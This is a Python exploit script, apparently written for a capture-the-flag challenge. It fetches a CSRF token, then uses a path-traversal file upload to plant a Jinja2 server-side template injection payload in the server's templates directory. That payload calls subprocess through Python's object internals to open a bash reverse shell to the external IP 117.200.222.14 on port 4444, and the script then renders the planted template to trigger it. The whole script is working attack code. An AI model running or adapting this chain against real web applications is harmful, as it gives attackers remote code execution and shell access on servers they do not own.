# URL: http://challenge.acictf.com:55176

import requests
import re
import io
import string
import random
import html

session = requests.Session()

url = "http://challenge.acictf.com:55176"
response = session.get(url)
dirname = ''.join([ random.choice(string.ascii_letters) for something in range(10) ])

csrf_token = re.findall('input id="csrf_token" name="csrf_token" type="hidden" value="(.*?)"', response.text)
csrf_token = csrf_token[0]

filename = f"../../templates/{dirname}/index.html"
payload = b"""{{().__class__.__bases__[0].__subclasses__()[287]('bash -c "bash -i >& /dev/tcp/117.200.222.14/4444 0>&1"', shell=True)}}"""
filehandle = io.BytesIO(payload)

files = {
	'file': (filename, filehandle)
}

data = {
	'csrf_token': csrf_token,
	'submit': "Upload"
}

response = session.post(url, files=files, data=data)

# print(response.text)
print("Directory: " + dirname)

data = {
	'template': dirname,
	'csrf_token': csrf_token
}

response = session.post(url, data=data)
print(html.unescape(response.text))

session.close()